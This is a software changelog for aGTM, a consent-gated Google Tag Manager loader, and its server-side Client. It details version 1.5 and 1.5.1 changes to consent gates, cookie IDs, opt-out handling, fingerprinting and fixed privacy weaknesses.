# Changelog

## Version 1.5.1 — *16.12.2026*

A Client-only release: the library (`aGTM.js`) is unchanged apart from its version number.
Two changes to how the sGTM Client identifies a visitor; details in `sgtmClient/README.md`
(Changelog, 1.5.1).

- **Fingerprint without Client Hints (F-378).** `sec-ch-ua`, `sec-ch-ua-mobile` and
  `sec-ch-ua-platform` are no longer hashed. GA4 hits that the Google tag sends from its
  service worker carry no Client Hints, so the same Chromium browser got two fingerprint IDs
  within one visit and a visit without consent split into two sessions. **If your container also
  runs a `serverside_fingerprint` variable, update it to v1.4 in the same publish** (not
  published here; available from the maintainers on request) and publish shortly after 00:00 UTC;
  visitors without a cookie get a new fingerprint ID once. Both templates share the input
  vectors `test/sgtm/fixtures/fingerprint-vector.json`. Import both as `.tpl` into the
  existing templates. Without that variable there is nothing else to update.
- **One spelling for the cookie ID (F-379).** New cookie IDs are always `C.1.{tenant}.{rand12}.{ms}`,
  independent of the *User ID Separator* (which now only shapes the fingerprint ID). The older
  spellings `C$1$…` (user_id v1.1 / aGTM ≤ 1.4) and `C.1$…` (1.5 with separator `$`) are read,
  used and re-written with dots. Before, a `C$1$…` cookie was never refreshed and ran out, so a
  returning visitor lost the cookie ID. Our session APIs (api4sgtm/api4sources) map `$` to `.` on arrival — your own must do the same — so their
  keys do not change. **Anything else that reads the cookie or `aGTM.d.session.uid`
  verbatim** (GA4 `user_id`, CAPI `external_id`, affiliate S2S, your own session API) sees
  each `$`-spelled ID change once to the dot form — map `$` to `.` there first or accept one
  change. A `user_id` variable must normalize the same way.

## Version 1.5 — *01.12.2026*

### Upgrading from 1.4 — the short version

Coming from 1.4.1–1.4.4 (1.4.3/1.4.4 were shipped only inside sGTM Client 1.4.4–1.4.7):
no function of a released 1.4 is removed. One config group is:

**Removed config options:** `ckPurposes`, `ckServices`, `ckVendors` (library 1.4.2–1.4.4) and
with them the `&ck=1|2` parameter on the `gtm.js` URL. Whatever read `ck` on the receiving side
gets nothing from 1.5 on; the consent decision reaches sGTM through the consent store
(`consent_store_url`) instead.

**New config options:** `user_id`, `session_salt`, `consent_store_url`,
`consent_store_enc`, `consent_poll_ms`, `consent_events` (1.4.x had the name but never took it
from the config, so it had no effect; an attribute filter goes into it as `'event[attr:value]'`,
`aGTM.c.consent_event_attr` is derived from that and is not an option of its own), `session`,
`allowEmptyConsentConditions` (already in 1.4.3), `jsErrors`, `uidc`, and the POST transport
`transport_url`, `transport_enc`, `transport_salt`.

**Only if you ran a pre-release 1.5 build:** these options existed there and are gone, with
no migration shim: `session_url`, `session_wait`, `session_timeout`, `session_gtm_on_deny`,
`session_consent_url`, `session_deny_service`; functions `aGTM.f.session_fetch`,
`aGTM.f.session_apply_denial`, `aGTM.f.xfetch`; data keys `aGTM.d.session_ready`,
`aGTM.d.consent_sent`.

**Behaviour you should know about before upgrading:**
- **The opt-out now holds** (`?aGTMoptout=1`): 13-month cookie for the whole domain (Safari:
  7 days), a stored consent no longer overrides it, nothing is sent while it stands, and the
  sGTM Client skips its APIs and deletes a user-ID cookie set before it (the bot check still
  runs). Privacy-policy texts
  that describe the old session cookie need updating — see README §Optout.
- The session feature no longer fetches anything from the browser — the sGTM Client
  delivers it. A standalone integrator without that Client keeps the plain consent flow.
- `chelp()` is **fail-closed** now: a required purpose/service/vendor against an empty
  consent string no longer counts as granted. If GTM stops loading somewhere after the
  upgrade, that requirement was never actually met before either.
- **Breaking: an EMPTY consent-condition table no longer loads GTM.** With `gtmPurposes`,
  `gtmServices` and `gtmVendors` all empty, GTM used to load for everybody — including a
  visitor who clicked *deny all*. The sGTM Client ships that table empty, so this is the
  most likely reason for "GTM stopped loading after the update". The fix is one row in the
  table; to deliberately run without a gate, set `allowEmptyConsentConditions: true`
  (Client: *Load GTM without any consent gate*).
- **Breaking (sGTM Client): no user-ID cookie without a consent requirement.** With
  *Consent Service*, *Purpose* and *Vendor* all empty — the delivered default — the
  Client used to create the 365-day user-ID cookie on **any** consent answer, including
  "deny all": most CMPs still report their essential services then (measured on CCM19:
  six "technically necessary" services after "only necessary → save"). An empty
  requirement now grants nothing, in every cookie mode. The three fields are visible in
  every mode except *Never*; fill in one (typically your analytics service). To keep the
  old behaviour on purpose, tick *Create the user ID cookie without a consent
  requirement*. Existing cookies are neither deleted nor stopped by this — an empty
  requirement is a configuration gap, not a withdrawal. When the gap blocks a cookie,
  the consent POST answers with `x-agtm-uid-cookie: no-consent-requirement` (F-165).
  **Ids already minted after a rejection** by the old default are still refreshed on
  every request (under `always` there is no deletion path at all). To remove them: fill
  in the requirement, switch *Cookie Mode* to *Consent Required* and tick *Delete Cookie
  if Consent is denied* — `/aGTM.js` then deletes the cookie of every visitor whose
  recorded consent does not meet the requirement. Alternatively change *Cookie Name*.
- **sGTM Client, *Consent Required*: the user-ID cookie is refreshed only on a recorded
  grant** (F-277). An existing cookie used to be refreshed on every `/aGTM.js` request unless
  a withdrawal was on record, so a missing signal (no Session API record, an outage, an
  expired session) counted as consent. Now it is set or refreshed only when the consent on
  record grants the requirement; otherwise it keeps its id and is neither refreshed nor
  deleted. The consent POST refreshes it on the next grant — the library sends one on the
  first page after the record expired, as long as the consent store is live. **Check this
  if you run *Consent Required* with the consent store switched off** (or with
  `consent_store_enc`, or only as a cross-site embed): no grant reaches the record there, so
  cookies minted earlier now run out instead of being refreshed. With **no** requirement
  filled in nothing changes (existing cookies are still refreshed, F-165). *Always* is
  unchanged as well.
- **sGTM Client: the fingerprint's geo part reads `X-Geo-*` first** (`x-geo-asn`,
  `x-geo-country`, `x-geo-asn-org`) and `x-geoip-*` only as a fallback, under the old key
  names. Where only `x-geoip-*` arrives, nothing changes. Where a gateway sets `X-Geo-*`, the
  fingerprint ID changes once (it rotates daily anyway); behind the measured Envoy-based
  gateway `x-geoip-*` could only come from the visitor. **If your proxy sets `x-geoip-*`, it
  must strip `X-Geo-*` sent by the visitor**, otherwise the visitor sets the geo part (F-281). If the container also runs `serverside_fingerprint`, update it to **v1.3
  in the same publish**, otherwise the two produce different IDs and sessions split (F-279).
- **sGTM Client: an `F.*` cookie no longer receives the stored consent** (F-280). The
  fingerprint is a hash without a secret; whoever could compute a visitor's fingerprint could
  send it as cookie, receive that visitor's stored consent and, if granted, have the session
  moved onto a `C.*` id in their own browser (lazy promote on `/aGTM.js`). `F.*` cookies only
  exist from early, unreleased v1.5 deploys; they are cleared, and the visitor reaches a `C.*`
  through the consent POST like anyone without a cookie.
- **sGTM Client: set a trusted *Client IP Address*.** Left empty, the Client takes the IP
  from `getRemoteAddress()`, which reads `Forwarded` / `X-Forwarded-For` — a visitor can send
  those, and with the IP and request headers of someone else derive that person's
  fingerprint ID and read the session data served for it (session ID, counters, GA4/Microsoft
  IDs, source, attribution). Nothing changes
  in behaviour (without the fallback there would be no IP in the fingerprint at all); the help
  text now says so, and debug mode logs when the fallback is used. Take the IP from a header your
  own proxy overwrites, e.g. *request_header_data* v1.2, *Automatic and safe* (F-278).
- **New: `gtm.js` says whether the user-ID cookie is granted (`uidc`).** With the new option
  `uidc: {service, purpose, vendor, any}`, every `gtm.js` request to an own `gtmURL` carries
  `&uidc=1` (granted) or `&uidc=0` (not granted, no decision yet, or the Client's
  auto-denial). The GTM Client serving `gtm.js` has no consent signal of its own on that
  request; this one tells it whether the consent is there. The sGTM Client fills the option
  from *Consent Service / Purpose / Vendor* (only when one is filled in or *Create the user
  ID cookie without a consent requirement* is ticked, and not under *Cookie Mode: Never*).
  It reports the consent, not the Client's cookie rule. The value is a snapshot at the
  moment `gtm.js` is requested — a receiver must not store it for later hits. Never sent to
  Google's `gtm.js`; a receiver reads a missing parameter as "not granted". Client users:
  re-import the template.
- **OneTrust: a region without a banner no longer blocks GTM.** Where a OneTrust
  geolocation rule shows no banner (`ShowAlertNotice: false`), nothing records a
  decision outside soft opt-in, and the adapter waited for one forever. It now reports
  the rule's default group state for those visitors, with the feedback
  `No banner shown (OneTrust geolocation rule)`. In an opt-out / notice-only region
  that is usually *every* group — check the rule if that is not what you want. Only a
  real boolean `false` counts (F-198). Not yet verified in a live no-banner region: if
  OneTrust has not filled its consent payload before any interaction there, the adapter
  keeps waiting as before.
- **Breaking, Consentmanager: a blocked CMP no longer loads GTM.** When `__cmp` stayed
  missing (typically an ad blocker), the adapter fetched
  `cdn.consentmanager.net/delivery/1x1.gif` on the 11th try — a third-party request before
  any decision — and on failure reported a decision with `blocked: true`, which the consent
  gate takes as "load GTM". Visitors whose CMP never asked them got GTM. Both are gone: no
  probe, and a missing CMP means no decision, so no GTM. **Expect fewer GTM loads on
  Consentmanager sites** — by the share of visitors who block the CMP (not measured; it was
  never visible, because those visitors were counted as loaded). Standalone: deploy the new
  `cmp/cc_consentmanager.min.js`; sGTM Client: re-import the template (F-164).
- **New option `jsErrors` (default `true`, no change).** The JavaScript error capture —
  `exception` events with message, script URL, line/column and `navigator` details — was the
  one data collection of the library without a switch. `jsErrors: false` installs no error
  listener at all. sGTM Client: checkbox *Capture JavaScript errors as "exception" events*
  (ticked by default; a container saved before it existed stays on). Configurator 2.2.1
  offers it too (F-190). Note what "sent after consent" does **not** cover: `aGTM_ready`
  carries the queued events (`hastyEvents`) and every error message (`aGTM.errors`), and a
  `noConsent` container receives `aGTM_ready` before any decision (F-253).
- **The auto-denial preset no longer overrides the CMP** (F-249). At init the library asks the
  CMP first when the sGTM Client delivered its auto-denial. A decision the CMP holds wins: a
  visitor who declined no longer gets GTM loaded by the preset, one who agreed gets their tags at
  once, and the decision is stored. Only while the CMP gives none does the library wait — up to
  5 init attempts (≈ 1.5 s) — before the auto-denial stands; meanwhile no consent counts, so
  events queue. **For a returning visitor without a decision GTM therefore loads up to ~1.5 s
  later than before.** A CMP that answers only after that is overruled: a grant until the next
  consent-poll tick, a denial for the whole page — with *Load GTM even under server-side
  auto-denial* on, GTM is already loaded and a later denial cannot unload it.
- **sGTM Client: the auto-denial is only built where it can be lifted** (F-251). With
  *Enable Consent Store route* off, with *consent_store_enc* on (the store then answers `501`
  and writes nothing) or with *useListener* on, it used to apply to every returning request
  of a session and masked a decision the CMP already held for the whole page — no consent
  poll runs there to replace it. Now the CMP decides: a visitor who agreed gets their tags
  from page 2 on, and one who never answers no longer gets GTM loaded by the auto-denial —
  **expect fewer GTM loads** in those setups. With the store off or *consent_store_enc* on, a
  decision stored earlier is no longer preset either (nothing would ever update it).
- **Consent Mode tag: a change on the page now reaches Consent Mode.** A tag on
  *Consent Initialization* runs once per page load, so a decision changed on the same
  page — a revocation included — reached Consent Mode only on the next page load
  (measured live: `analytics_storage` stayed granted after "revoke all"). Fired by the
  event `aGTM_consent_update`, the tag now sends only a Consent Mode Update (no Default,
  region, `wait_for_update` or `gtagSet`; Microsoft UET gets `consent update`) — so **add
  the Custom Event `aGTM_consent_update` as a second trigger to the existing tag** and set
  its tag firing option to **Once per event** (with *Once per page* the second trigger never
  fires); no second instance, the mapping stays in one place. Re-import the template (new
  permission: read the dataLayer key `event`), and switch off the CMP's own Consent Mode
  push if it has one. See `gtm/tags/consent-mode/README-gtm-tag-consent-mode.md` (F-242).
  The 2025 workspace export carried the old template, only the page-load trigger and *Once
  per page*; it is replaced by `gtm/aGTM-container-template-web.json`, which has both triggers
  and *Once per event*.
- **sGTM Client: a visitor without a user-id cookie no longer receives a stored consent.**
  Without a cookie the session is keyed on a server-side fingerprint that is not
  per-visitor, so the stored consent of a stranger could be handed to them. Those visitors
  get no preset and go through the CMP; a returning one with **nothing on file** gets the
  Client's auto-denial (where it applies at all — see F-251 below) (with `auto_deny_load_gtm`, GTM loads; no tag that requires a CMP consent fires; GTM itself loads, and so does any tag without a consent condition).
  Expect consent rates and the GTM load ratio to move. Because the counter belongs to the
  fingerprint, a first-time visitor sharing it with someone who was there in the last 30
  minutes counts as returning too.
- **Breaking (rare), sGTM Client: a container ID listed twice keeps its consent check.** Two rows of the
  container table that resolve to the same ID used to collapse into the last one — if that
  was the row without *Consent Check*, the container loaded before any decision. Now the
  row with *Consent Check* wins as a whole row (its URL and URL parameters, nothing
  merged); with the same setting the later row wins, as before. The `warn` line names the
  dropped row. Where the open row came last, that container now waits for consent — fewer
  GTM loads there. **If the open row is the container that loads your CMP** (the `noConsent`
  pattern), the CMP no longer loads and no decision can be made at all — give that container
  an ID that cannot collide (F-192).
- **sGTM Client: the user-id cookie default is `_tpf`** (it was `_TPU` during v1.5
  development). A cookie written under the old name is read, carried over and retired, so
  nobody loses their id.
- The "aGTM - DL Repeat" tag needs library **1.5+** — against an older library it warns
  and does nothing.
- **Breaking, "aGTM iFrame Support" tag: an empty hostname allow-list now rejects every
  message** (it used to accept any http/https origin). If you use that tag, enter your
  hostnames before publishing — otherwise iFrame events stop arriving. The tag logs one
  line to the console when this happens.
- **Breaking, same tag: a regex allow-list entry is anchored now.** An entry that used to
  match subdomains by substring (`example\.com` matching `shop.example.com`) matches
  exactly and nothing else from now on. Rewrite it as `.*\.example\.com`, or better, use
  one exact row per hostname with "Regexp?" off.
- **Behaviour change, same tag: `_noConsent` arriving from an iFrame is stripped by
  default** (`_post`/`_post_sent`/`_noDLPush` always). If your iFrame sends functional or
  legally required events with that flag, they now wait for the consent decision instead
  of firing immediately — switch on "Allow `_noConsent` from iFrames" to get the old
  behaviour. Keys with a leading `_` are dropped as a rule, so do not use `_` prefixes for
  your own payload fields.
- sGTM Client only: the "URL Parameters" column starts working (see below).
- sGTM Client, *Cookie Mode: Consent Required*: a withdrawal the Session API has on record
  now deletes the user-id cookie on `/aGTM.js` too (with *Delete Cookie if Consent is
  denied*), and stops refreshing it either way. Before, only the consent POST could.
  **Changing the consent requirement** thereby deletes the cookie of every returning
  visitor whose recorded consent does not meet the new one (logged as `warn`).

- **sGTM Client, cross-origin setups (sGTM on a subdomain such as `rp.example.com` serving
  `www.example.com`): the consent store works now** (F-160) — it never did before. Needs
  library **and** Client from this build, and with *Cookie Domain* `auto` a proxy that passes
  the public host on (`Host`, `X-Forwarded-Host` or `Forwarded`).
- **Breaking, sGTM Client on a domain OTHER than the site's** (e.g. a hosting platform's
  default host serving `www.shop.example`): the site's hosts must now be listed in the new field
  *Additional CORS Origins*. Otherwise the browser marks the request `cross-site` and the
  Client serves the library **without** session data — no uid, no stored consent, no
  Sources write — and refuses the consent POST. GTM still loads through the normal CMP flow;
  what is lost is the preset. The page is recognised by its `Referer` (the browser default
  sends at least the origin); a page with `Referrer-Policy: no-referrer` or `same-origin` must load the script
  with `crossorigin="use-credentials"` instead, so that the browser sends an `Origin`.
  Enter hosts in Punycode (`xn--…`), as browsers send them. Such a page shows a console
  warning `[aGTM] Served WITHOUT session data`, and the response carries
  `x-agtm-preset: withheld-cross-site`. Same-domain setups (the cookie
  domain and its subdomains) need nothing. Reason: the Client used to hand every visitor's uid, sid and stored consent
  to any page that asked — by `fetch()` (it echoed every `Origin`) and by `<script src>`
  (F-189). **On a hosting platform's shared domain this is not enough**: other customers of the
  platform count as `same-site` and keep full access — use a custom domain of your own (F-241).
- **Own consent-store endpoint** (standalone integrators setting `consent_store_url`
  themselves): the POST is now `text/plain` with credentials — see
  [README-for-Integrators](README-for-Integrators.md) §"The consent-store endpoint".
- **sGTM Client: the fingerprint hash now changes daily.** If the same server container
  also runs the `serverside_fingerprint` variable (e.g. as the fallback of `user_id`),
  update it to **v1.2 or later** in the same publish (**v1.3** when you also take the geo
  change below — coming from 1.4 that is the case), never the variable alone — otherwise the
  Client and the variable produce different IDs for the same visitor and their sessions
  split. Publish shortly after **00:00 UTC** (the day is UTC, not local time): on the
  publish day every cookieless visitor gets a new key once, and at midnight that happens
  anyway. Expect a one-day bump in visitors/sessions counted by fingerprint.

The full per-change rationale follows; it is long because it doubles as the design
record. If you only want to know what to touch, the points above are it.

### Fixed — documentation: `muidga4` is a GA4 `cid` only with GA consent

The session docs called `aGTM.d.session.muidga4` "usable as-is for the GA4 `cid`" without a
condition, and the privacy data-flow record gave it the lifetime of the session window. The
Session API derives it from the user id, so with a `C.*` cookie its prefix stays linkable for
the cookie's lifetime (up to 365 days). `README-for-Integrators.md`,
`README-for-Developers.md` and `PRIVACY-DATAFLOW.md` now say: send it to Google only with GA
consent; without it, use an id that is random per session (`uidga4`, where the Session API
returns it). No code change.

### Fixed — `aDOMready` / `aPAGEready` were pushed even with `dlStateEvents` off

When GTM was injected before `DOMContentLoaded` or before `load` (common for `load`, e.g. with
a consent preset from the sGTM Client), the library attached `domready` / `pageready` directly
as listeners. The browser passes its Event object, which the functions took for a
caller-supplied event: it was pushed to the dataLayer regardless of `dlStateEvents`, carrying an
extra `isTrusted` field. The listeners are now wrapped, so the events follow `dlStateEvents`
again. **If a container triggers on `aPAGEready` / `aDOMready` while `dlStateEvents` is off**, it
only worked by this accident — set `dlStateEvents: true` (sGTM Client: *Fire GTM dataLayer Events
"aDOMready" and "aPAGEready"*).

### Fixed — help texts of all templates checked against the code

Every help text, label and option name of the GTM templates and the sGTM Client was read against
the code. Texts that promised something the code does not do now describe what it does:

- **sGTM Client:** the DOM/page events are named `aDOMready` / `aPAGEready` (the label said
  "DOMloaded"); *Cookie Mode: Never* still deletes a user-ID cookie on an opt-out; the
  *Consent Check Conditions* table only decides whether GTM loads, the user-ID cookie follows
  *Consent Service / Purpose / Vendor* (one literal name per field, OR) — both texts now say so.
  The dead table *Consent-based GTM URL Parameter Handling* is labelled "No effect – do not use".
  New or corrected texts for the bot check, consent store, transport URL, cookie domain,
  debug suffix and more. CMP option "Clickkeks" renamed to "Clickskeks" (label only, the
  stored value is unchanged).
- **Pageview Events tag:** "At DOMready" / "At PAGEready" currently send immediately (use a
  DOM Ready / Window Loaded trigger); the URL timer runs in every browser unless the fallback
  box is ticked; the viewport relation is page height ÷ viewport height.
- **Click, Form, Scroll, Timer tags:** the "additional parameters" text no longer speaks
  of a "text copy event"; the Timer tag takes one number of seconds per row, not a list.
  **Copy, DL Repeat, iFrame Support tags and the variables:** help texts added or corrected.
- **Consent Mode tag:** CH and GB are no longer called EEA countries; `wait_for_update`, the
  default settings and the Microsoft UET/Clarity behaviour are described as they work.
- READMEs and `EVENTS.md` corrected in the same places.

Code defects found on the way are tracked separately (they are not fixed by this change).

### Fixed — Klaro: a purpose with several services counted as granted when they were declined

`cc_klaro` 1.2: the purpose check read the whole list of a purpose's services instead of one
service at a time (`s_p[p]` instead of `s_p[p][i]`). The lookup in Klaro's consent object then
found nothing, and a purpose with two or more services was reported as granted although the
visitor had declined every one of them. That opened every condition built on Klaro purposes:
`gtmPurposes`, the sGTM Client's *Consent Purpose* for the user-ID cookie, and `uidc`.
Conditions on Klaro services and purposes with a single service were not affected.
Update `cmp/cc_klaro.min.js`; sGTM Client users re-import the Client template (the embedded
copy is synced by the build). Test: `test/cmp/klaro.test.js`.

### Fixed — `init()` after `config()` no longer logs the error `e1`

`init()` called `config()` unconditionally. On the documented order — `config()` first, then
`init()`, which is also what the sGTM Client serves — that second call hit the "already
configured" guard and logged `e1` on every page view: a false alarm in the Inspector and in
`aGTM_debug.js` that buried a real double `config()` call of the page. `init()` now calls
`config()` only when it has not run yet. No change in behaviour.

### Changed — CSP nonce: aGTM takes the nonce of the script that loaded it

With `nonce` empty, aGTM now uses the nonce of the `<script>` element that loaded it (read
while `aGTM.js` runs, via `document.currentScript`) for every script it injects. Under a
nonce-based CSP a loader that passes its own nonce on (`s.nonce = document.currentScript.nonce`)
is therefore enough. A configured `nonce` still wins. **sGTM Client:** the *Nonce Value* field
can only ever carry a fixed nonce — the Client sees nothing but the `/aGTM.js` request, and a
per-page-view nonce is in none of its headers. The README recommended a variable that reads it
from "a request header or the page", which cannot work; the field help now describes the loader
way, and the README adds that `'strict-dynamic'` covers only external scripts — aGTM's inline GTM
code and GTM's Custom HTML tags still need the nonce.

### Added — sGTM Client: ASN block list (`asn_block`)

New field *Block these ASNs (403, no library)*. A request for `/aGTM.js` whose network
(Autonomous System) is on the list gets a 403 and no library — before the bot check, the
session lookup and the Sources call; the consent POST route is not affected. Empty (the
default) = off. Entries go one per line or separated by commas or semicolons; `AS150436`,
`ASN150436` and `150436` are the same, and words that are not an ASN are skipped, so
`AS150436 (BytePlus)` works as copied from a report — but a bare number in such a comment
("seen 3 days") counts as an ASN. An entry with no ASN at all is announced
in the response header `x-agtm-asn-ignored` and in the debug log instead of silently switching
the block off. ASN `0` (reserved) never matches. The ASN is read from `X-Geo-ASN` (fallback
`x-geoip-asn`), the same header the fingerprint uses; a missing header blocks nobody. A blocked
request carries `x-agtm-block: asn`, so a gateway log can count blocks — and false blocks —
apart from the bot check's 403. Independent of the bot check and its mode; the Client logs it
in debug mode only.

Why: rotating cloud scraper pools run a real browser without a bot string, so the user-agent
filter misses them, an ASN reputation at the filter service is a score and never sets
`isBot`, and an IP filter at the gateway sees only the CDN in front of the site. On the
measured setup a forged `X-Forwarded-For` did not change `X-Geo-ASN` through the CDN on the
shop's own host; called directly on the sGTM host it did, and there a listed network can
escape the block. A whole ASN is coarse: cloud and CDN networks also carry VPN exits, privacy
relays and company gateways — list only networks without real visitors.

### Fixed — five CMP adapters swallowed every in-page consent change, a withdrawal included

`cc_jtl_consent`, `cc_matomo`, `cc_perspectivefunnel`, `cc_secure_privacy` and
`cc_shopify_consent` set `hasResponse = true` and then fell off the end of `consent_check`,
returning `undefined` — the same fault fixed for Tramino in this release. On the `'init'` path
the next 500 ms tick healed it; on `'update'` `run_cc()` restored the previous state, so a
change in the banner (a withdrawal included) took effect only after a reload, and with a
Client preset carrying a stored grant the withdrawal never reached the consent store. All
five now `return true`. The Shopify adapter no longer calls `Shopify.loadFeatures` before
checking that `Shopify` exists. A structural test now requires every `cmp/cc_*.js` to end its
success path with `return true`. **sGTM Client users:** the embedded copies are re-synced —
re-import the Client template for the fix to reach your site.

### Fixed — documentation: examples that could never load GTM, and an integration snippet without `c`

- Cookiebot examples (README, README.de, README-for-Developers, the `config-builder` skill)
  required `gtmServices`, which the Cookiebot adapter never fills (it reports categories in
  `purposes`); with the fail-closed gate GTM never loaded. They now use
  `gtmPurposes: 'statistics'`. The German OneTrust and Usercentrics examples used `cmp` values
  without an adapter (`'onetrust'`, `'usercentrics2'`) and an OneTrust condition the adapter
  never fills. If you copied one of these, check your `cmp` value and condition field against
  [cmp/README-cmp.md](cmp/README-cmp.md).
- `sgtmClient/website-integration-code.html` and the notes in the Client template showed a
  2025 loader without the `c` parameter (page URL and referrer). Without it the Client skips
  the Sources API and cannot see a page-URL opt-out. **If you copied it, replace your loader**
  with the one in `sgtmClient/README.md`, Usage step 1.
- New note: Google Search Console ownership verified through the Tag Manager method does not
  survive the switch to aGTM — add another verification method first.

### Changed — container templates replace the 2025 workspace export

`gtm/aGTM-GTM-Workspace-Template-18.json` (a July 2025 export carrying library 1.4.1, an old
Consent Mode tag and the pre-hardening iFrame tag) is gone. Two starting points for a new setup
take its place, derived from a live v1.5 setup with the site-specific parts removed:

- `gtm/aGTM-container-template-web.json` — the seven aGTM tags (Consent Mode, DL Repeat, Timer,
  Forms, Scroll Events 1.2, Copy, Click) with the current templates from this repo, plus a GA4
  skeleton: Google tag, `page_view` and the e-commerce event tags.
- `gtm/aGTM-container-template-server.json` — the aGTM Client only. **The consent condition
  table is empty, so the Client loads no GTM until you add a condition** (fail-closed since
  1.5). The `aPageview` and `DOMloaded`/`PAGEready` events are switched on, because the web
  tags fire on them.

Every object you have to fill in is prefixed with **⚠** and carries a note starting with
`ADJUST:` (the client carries the note only, because GTM compares client names literally). The full list is in `gtm/README-gtm-templates.md` § Container templates.
`./build.sh` now re-syncs the templates embedded in both files
(`scripts/update-container-templates.js`), and `test/gtm/container-templates.test.js` fails when
they drift from the repo — the stale-export problem of the old file cannot recur silently.

### Fixed — the opt-out holds: 13 months, whole domain, and a stored consent no longer overrides it

The opt-out link (`?aGTMoptout=1`) is meant for privacy policies: the visitor objects to all
measurement. It did not hold:
- **A stored consent loaded GTM anyway** (F-252). The sGTM Client calls `aGTM.f.config()` with
  the visitor's stored consent before `init()`, and that preset loaded GTM before `init()`
  checked the opt-out. `config()` now checks it first.
- **The Client kept calling its APIs** (F-259): Session API, Sources API and the user-ID cookie
  ran for a visitor who had objected. With the cookie, or `?aGTMoptout=1` on the page (read
  exactly like the library reads it, hash routes included), the Client now serves the library
  without any of them and answers consent POSTs with `204` without storing anything. A user-ID
  cookie set before the objection is deleted (F-263), independent of the cookie-delete switch.
  Its *Debug* field no longer switches the opt-out off. The bot check still runs: it protects
  the endpoint, not the measurement (F-264).
- **Nothing is sent after the opt-out.** `aGTM.f.fire()` and `aGTM.f.xsend()` return at once,
  so `_noConsent` and `_post` events no longer reach the network either.
- **The cookie was a session cookie**, so the objection ended with the browser. It now lasts
  13 months, renewed on every visit (Safari caps script cookies to 7 days), and its value is
  the day of the objection — not the millisecond, which would identify the visitor.
- **The cookie was host-only**, so a Client on a subdomain never saw it. It is now written for
  the registrable domain (the shortest parent domain the browser accepts).
- `?aGTMoptout=0` deletes the cookie; it used to set it to `0`.

A cookie from an older version (`1`, session, host-only) is taken over on the next visit.
A later consent in the cookie banner does **not** lift the objection: no CMP adapter can tell
a fresh decision from a stored one, so the way back is `?aGTMoptout=0`. Limits, all in
README §Optout: the cookie covers every aGTM installation on the registrable domain; a Client
on a different registrable domain does not see it; in a single-page app the link must load
the page; on plain `http://` the browser drops the `Secure` cookie.

### Changed — Scroll Events tag 1.2 warns on a library older than v1.5

On an older library the tag still measures, but `aGTM.f.evLstn` there ignores the
passive/throttle options, so the scroll and resize listeners run unthrottled — silently.
The tag now writes one console line in that case (F-227) — a plain log line, since
`logToConsole` has no level; a console filtered to "Warnings" does not show it. It needs read access to
`aGTM.f.throttle` and the `logging` permission for that; GTM shows the permission change
when the template is updated.

### Fixed — Clickskeks: "nothing granted" was reported as "partially accepted"

`cc_clickskeks` 1.1: the feedback cascade tested for zero configured purposes after
returning early on exactly that case, so `Consent declined` was unreachable and a visitor
who granted nothing got `Consent partially accepted` (F-199). Only `aGTM.d.consent.feedback`
changes; which purposes count is untouched. Because `feedback` is part of the consent
hash, a decline stored as "partially accepted" is re-POSTed once with the corrected
feedback (and emits one `aGTM_consent_update`).

### Fixed — a CMP adapter that throws, or one that is not there yet

- **`consent_check` throws** (F-254): `run_cc` now catches it and treats it as "no
  decision" on every path — whatever the adapter wrote before throwing is undone, including
  a half-written `hasResponse` on a plain `init`. `e_consent_check` is logged once per page.
  Before, the exception escaped; on the synchronous call from `config()` (the sGTM Client's
  auto-denial preset asks the CMP there) it aborted the page snippet before `init()`, so no
  listener and no `noConsent` container started. Two consequences to know: a throwing adapter
  no longer reaches `window.onerror`, so the `jsErrors` capture does not report it — look for
  `e_consent_check` in `aGTM.l`; and **with the auto-denial preset, an adapter that keeps
  throwing now lets the auto-denial stand after the 5 attempts (~1.5 s)**, exactly like an
  adapter that reports no decision — GTM loads if the Client's `autoDenyLoadGtm` is on.
  Before, the aborted snippet meant GTM never loaded on such a page.
- **No `consent_check` yet, auto-denial preset delivered** (F-255): `gtmConsent` was left at
  the preset's value, so `fire()` let events and their `_post` through although nobody had
  decided. It is now held at `false` until an adapter answers; the 5-attempt window starts
  only once there is an adapter. Affects Client-served pages whose adapter arrives late (no
  "Used CMP" selected and `consent_check` defined by the page later); the preset itself only
  ever comes from the Client.

### Changed — sGTM Client: the visitor's uid is no longer written to the server log

Every `/aGTM.js` request logged `✓ aGTM Config built` with `uid`, `sid` and `ret` at `info`
level — outside debug mode, and the template's `logging` permission covers all environments.
Anyone with access to the server container's logs could read every visitor's ID. The line is
now debug-only, and so is the response body of a failed user-ID promote (its error format is
not specified and may carry the uid; the warn line keeps the status). Takes effect with the
next Client import.

### Changed — `aGTM.min.js` is ~0.9 KB smaller, with no change in behaviour

38,334 → 37,411 bytes (gzip level 9: 11,575 → 11,487). Two changes, both invisible at runtime:
the library is minified without `--keep-fnames` — its API functions are properties
(`aGTM.f.x = function …`) and keep their names regardless; only local helpers inside a function
are now shortened — and `config()` sets its options through a local shorthand instead of
spelling out `aGTM.f.an(…)` for each of its thirty-nine options. `new Date().getTime()` became
`Date.now()`. The CMP files are still built with `--keep-fnames` and are unchanged.
The size budget in `test/size-budget.test.js` drops from 38,500 to 38,000 bytes raw; the gzip
ceiling stays at 11,600 so the room goes to the next fixes. The test suite can now run against
the shipped build: `AGTM_SRC=./aGTM.min.js bun test` (it passes in full).

### Changed — consent store: a final refusal is not retried

Measured on one tenant after the F-236 update (Session API log): the healing of a cookie-bound
`C.*` uid works (consent 404 for `C.*` from ~1,800 to ~150 a day, 3 failed heals in 24 h). For
cookieless visitors (`F.*` fingerprint uid, never healed — F-156) the consent write answered
`404` 10,000 to 126,000 times a day — up from ~650 a day, sharply, with that update. Why is open
(F-249). From the code (not measured): the library repeated every such refusal up to twice.

- **Library:** a 4xx other than 408/429, and a 501, is the server's final answer for that
  consent state — one POST, no retry. 408/429, other 5xx and no answer (status 0) are retried as
  before (at most 3 POSTs per state). This cuts the repeats for refusals that cannot heal within
  the page (404 after the Client's own healing, 400, 501 for an obfuscated body). The Client's
  cross-site 403 carries no CORS headers, so the browser reports it as status 0 — still retried.
- **sGTM Client:** the `404` for an `F.*` uid now also answers with
  `x-agtm-consent: not-persisted-fingerprint`. It still logs at `warn` — not healed by design,
  but while the cause of the volume is open, that line is the live signal.

What a missing write means is not settled: since the auto-denial applies again to cookieless
visitors with nothing on file (`258aeff`), a failed `F.*` write can decide between "no preset" and
"auto-denial" on the next page, depending on whether the session still exists (F-249). Read
against the code, and assuming the Session API's stated meaning of a `404` (no live session —
not verified by us): the next page starts a new session (counter 0) and gets no auto-denial.
Where it does happen (another tab opened the new session first, or the write failed with a live
session), the library now asks the CMP first (see *the auto-denial preset no longer overrides the
CMP* above), so a decision the visitor made — grant or denial — wins at init either way.

